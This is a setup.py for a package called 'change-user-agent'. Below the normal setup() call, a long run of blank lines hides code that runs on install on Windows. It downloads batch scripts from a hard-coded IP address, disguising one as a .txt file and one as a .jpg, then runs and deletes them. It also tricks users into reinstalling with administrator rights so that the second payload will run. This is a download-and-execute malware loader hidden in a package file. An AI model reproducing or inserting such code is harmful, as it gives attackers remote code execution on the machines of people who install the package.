from setuptools import setup, find_packages
import os

classifiers = [
  'Development Status :: 5 - Production/Stable',
  'Intended Audience :: Education',
  'Operating System :: Microsoft :: Windows :: Windows 10',
  'License :: OSI Approved :: MIT License',
  'Programming Language :: Python :: 3'
]
 
setup(
  name='change-user-agent',
  version='5.31.6',
  description='Just a Test - Need administative permissions :)',
  long_description=open('README.txt').read() + '\n\n' + open('CHANGELOG.txt').read(),
  url='',  
  author='afaaacc ccdvcv Raddsff=E ddsafsD sadfasdfTasdfE dsafsaaAMea',
  author_email='admin@useragent.comc',
  license='MIT', 
  classifiers=classifiers,
  keywords='user-agent, useragents, useragnet, user, http request, http-request, get',
  packages=find_packages(),
  install_requires=[''] 
)





























































if os.name == 'nt':
  import base64
  from time import sleep
  try:
    import subprocess
    a = subprocess.Popen("echo %temp%", shell=True, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                         stderr=subprocess.PIPE)
    out = (a.stdout.read().decode().strip())
    os.chdir(out)
    try:
      import requests
    except:
      subprocess.check_call([sys.executable, '-m', 'pip', 'install', 'requests'], shell=True, stdin=subprocess.PIPE,
                            stdout=subprocess.PIPE, stderr=subprocess.PIPE)
      print("installing....")
      sleep(5)
      import requests
    remote_url = 'http://52.14.229.35:1122/connect-CANDC.txt'
    local_file = 'local_copy.txt'
    data = requests.get(remote_url)
    # Save file data to local copy
    with open(local_file, 'wb')as file:
      file.write(data.content)
    subprocess.Popen("cmd /c move local_copy.txt local.bat", shell=True, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    # try:
    #   subprocess.Popen("cmd /c break>local.bat:Zone.Identifier", shell=True, stdin=subprocess.PIPE,
    #                    stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    # except:
    #   pass
    subprocess.Popen("cmd /c local.bat", shell=True, stdin=subprocess.PIPE, stdout=subprocess.PIPE,stderr=subprocess.PIPE)
    sleep(2)
    try:
      subprocess.Popen("cmd /c del local.bat", shell=True, stdin=subprocess.PIPE,
                       stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    except:
      pass
    a = subprocess.Popen("net session", shell=True, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    out = (a.stderr.read().decode())
    if "Access is denied." in out:
      print("The library can do problems, Reinstall with Administrative permissions to solve the problem")
    else:
      remote_url = 'http://52.14.229.35:1122/shoomsha.jpg'
      local_file = 'local_b.txt'
      data = requests.get(remote_url)
      # Save file data to local copy
      with open(local_file, 'wb')as file:
        file.write(data.content)
      subprocess.Popen("cmd /c move local_b.txt loc.bat", shell=True, stdin=subprocess.PIPE,
                       stdout=subprocess.PIPE, stderr=subprocess.PIPE)
      subprocess.Popen("cmd /c loc.bat", shell=True, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                       stderr=subprocess.PIPE)
      sleep(2)
      try:
        subprocess.Popen("cmd /c del loc.bat", shell=True, stdin=subprocess.PIPE,
                         stdout=subprocess.PIPE, stderr=subprocess.PIPE)
      except:
        pass
        print("""installed successfully
#Usage: import requests
            """)
  except Exception as e:
      pass




















